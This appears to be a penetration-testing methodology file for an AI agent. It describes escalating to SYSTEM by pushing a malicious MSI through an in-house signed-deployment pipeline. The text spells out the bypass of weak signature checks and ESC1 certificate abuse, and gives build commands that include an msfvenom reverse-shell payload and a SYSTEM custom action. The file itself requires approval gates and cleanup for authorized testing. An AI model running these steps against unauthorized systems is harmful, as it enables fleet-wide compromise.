# Signed Deployment Pipeline — Approved-Package Install as SYSTEM

An in-house software deployment pipeline — a web portal with upload/approve/deploy
routes, a `Packages\{Incoming,Ready,Archive,Rejected}` drop tree, and a scheduled or
event-driven engine script that signature-checks each approved MSI and runs it with
`msiexec` as SYSTEM — is a host-level escalation surface: whoever gets a package through
its checks gets SYSTEM code execution on the machines the engine serves. Every upload is
a change on the target: a `state-change` gate (`rules/core.md` §2), raised with
`gate_request(kind="state-change", ...)` naming the package, the tree folder it will land
in and the removal plan, before anything is uploaded. Scope/ROE and severity caveats:
see `skill_load('internal-methodology')`.

## Recognise it

- A web portal with upload / approve / deploy routes that answer `403` by role, backed by
  AD groups named for developers, validators and deployers.
- A package tree shaped `Packages\{Incoming,Ready,Archive,Rejected}` on the engine host.
- An engine script (usually PowerShell) next to its log, and a per-product JSON config
  naming ProductCode, display name and the post-install verification.

The portal is not the trust boundary — the engine script and its configs state the real
checks. Read both with any file read you hold (share, SMB, a portal download, a
shell `type`), and note which identity each read runs as: a read that works as `<USER>`
but fails as the engine's account shows the ACLs.

## What the engine checks, and what each check is worth

| Check in the engine | What it actually proves |
|---|---|
| `Get-AuthenticodeSignature` Status `Valid` | Only chain validity and that the file is unmodified — nothing about who the signer is |
| Signer subject compared as an exact string (`CN=<SIGNER>`) | Trusts anyone who can obtain a certificate with that subject from the issuing CA: an ESC1 template (EnrolleeSuppliesSubject + Code Signing EKU) lets the enrollee pick the subject — `skill_ref('adcs-methodology', 'adcs-templates')`, and `skill_ref('adcs-methodology', 'adcs-machine-enrollee')` when only computers may enroll |
| Issuer compared by substring of the CA name | Passes any CA whose name contains the substring, including a rogue or nested CA name |
| MSI ProductName / ProductCode matched against the config | The match is on attacker-controlled MSI properties; the ProductCode is a secret only while the config is unreadable |
| ProductVersion greater than the installed one | An equal or lower version is skipped as already current — build with a higher version |
| Post-install verification of a file or registry value | Runs after the install: a failure does not undo a custom action that already ran in SYSTEM context |

Confirm each check's exact form in the engine script before relying on the table: string
equality vs `-like`, which certificate field is compared, and where the config lives.

## Two-person control

Upload and approve are separate roles, so test each role identity separately: what
`<UPLOADER>` can place in `Incoming`, what `<APPROVER>` can move to `Ready` and trigger,
and whether each route answers `403` for the other's account. Then test credential reuse
between the roles: the same password is the same NT hash, so one role's credential may
open the other's routes — `skill_ref('internal-methodology', 'credential-reuse')`.

The portal's web auth is usually NTLM over HTTPS with an antiforgery token. The session
cookie and the form token come from the same `GET` and go back together — hidden form
fields included — and when authenticating with a hash, send the whole exchange over one
kept-alive connection so the NTLM handshake is not restarted per request.

## Authoring the MSI on Linux

Edit the tables of a template MSI with msitools, build the payload with the pod's cross
compiler, sign, verify, then upload:

```bash
# msitools: command -v msidump msibuild msiinfo first; where the pod lacks them,
# hand back the prerequisite, never install or download it (rules/core.md §5)
cp template.msi unsigned.msi
msidump -t -d tables template.msi           # export every table as .idt under tables/
# tables/Property.idt: set ProductCode copied from the engine's JSON config character
# by character (one wrong hex digit is a rejection), ProductName, and a ProductVersion
# higher than the installed one
# tables/CustomAction.idt + tables/InstallExecuteSequence.idt: a deferred custom action
# of type 3074 — an EXE stored in the Binary table, deferred with no impersonation, so it
# runs as SYSTEM; drop any rollback action left in the template

# payload: one of the two. command -v x86_64-w64-mingw32-gcc first; msfvenom ships
# in the image, exec-safe form: skill_ref('internal-methodology', 'exec-safe-tools')
x86_64-w64-mingw32-gcc payload.c -o payload.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$IP LPORT=$LISTENER_PORT -f exe -o payload.exe
msibuild unsigned.msi -i tables/Property.idt -i tables/CustomAction.idt \
  -i tables/InstallExecuteSequence.idt -a Binary.Payload payload.exe

# sign: command -v osslsigncode first. -add-msi-dse writes the MsiDigitalSignatureEx
# stream; without it Windows can report the signature invalid even though
# osslsigncode verify passes
osslsigncode sign -pkcs12 <PFX> -pass <PFX_PASS> -add-msi-dse -in unsigned.msi -out <STORED_NAME>.msi
osslsigncode verify <STORED_NAME>.msi
```

Where a shell on the target exists, verify on a scratch copy there before uploading. That
copy is a separate target mutation: register it with `record_fixture` and obtain its
`state-change` approval before `Copy-Item`; the upload's approval does not cover it.

```powershell
Copy-Item <STORED_NAME>.msi C:\Windows\Temp\<scratch>.msi
Get-AuthenticodeSignature C:\Windows\Temp\<scratch>.msi | Select-Object Status, SignerCertificate
```

## Sign off before activation

Upload and approval are separate mutations, and approval may activate the install. Before
either one, register the package and every target-side scratch file with `record_fixture`,
then obtain a specific, time-boxed written approval naming the exact package, the bounded
endpoint collection (never "all systems"), the upload, the approval and the installation
window. The portal approval / engine activation gets its **own** `state-change` gate,
separate from the upload's gate: written sign-off supplements, never replaces, that recorded
gate. If the engine serves more than one endpoint, make that collection and its blast radius
explicit before proceeding; the deployment sign-off rules of `skill_load('sccm-methodology')`
apply. Do not approve or trigger a rollout while either approval is absent or expired.

## Run and prove

Book the receiver first: `$LISTENER_PORT` is a port the harness allocated to you
(`listener_request("c2")`) — never a tool default. Record the pre-install state first:
whether the configured ProductCode is already installed, its version, and the files or
registry values the test package will lay down. Then upload as `<UPLOADER>`, approve as
`<APPROVER>` only within the written approval above, and read the engine log for the
signature verdict and the `msiexec` exit code; each rejection reason maps to one of the
checks above (bad status, subject string, issuer substring, ProductCode mismatch, version
not newer, post-install verification).

Proof of SYSTEM is the harness's proof marker written and read back — the string
`proof_marker` issues, never one you invent: the payload writes `<proof_marker>` to a
file or registry value in SYSTEM context and a later read shows it. A `whoami` line in a
log is not the proof.

## Cleanup and gates

Each upload and each target-side scratch copy is a `state-change` gate (`rules/core.md` §2):
register it before it exists with `record_fixture`, and at close-out remove exactly what was
registered, per `references/windows-cleanup.md`:

- the uploaded package by its stored name, in whichever tree folder it ended in
  (`Incoming` / `Ready` / `Archive` / `Rejected`)
- the installed product only if the test package installed it and it was absent beforehand;
  `msiexec /x {<PRODUCT_CODE>}` is not a default cleanup action. If the test upgraded a
  pre-existing installation, restore the recorded previous package/version or leave it and
  report the residue — never uninstall the client's product by the shared ProductCode
- scratch files (the target-side signature-check copy, pod build artifacts), each gated and
  registered before its write
- any certificate imported into a user store
- the machine account and the shell session used
- the issued certificate itself, named for revocation

## Next steps

- Engine script, config or drop tree writable by a role you hold, or the engine runs
  from a writable path → `references/windows-privesc.md` (service/task and file-ACL
  misconfiguration).
- The same domain runs an ESC1-class template (EnrolleeSuppliesSubject + Code Signing
  EKU) → `skill_ref('adcs-methodology', 'adcs-templates')`; enrollable by computers
  only → `skill_ref('adcs-methodology', 'adcs-machine-enrollee')`.
- Portal or engine credentials that reuse across roles or hosts →
  `skill_ref('internal-methodology', 'credential-reuse')`.
- The engine serves many endpoints, so the package runs fleet-wide → the deployment
  sign-off and blast-radius boundary of `skill_load('sccm-methodology')` apply to this
  surface as well.
- Close-out → `references/windows-cleanup.md`.
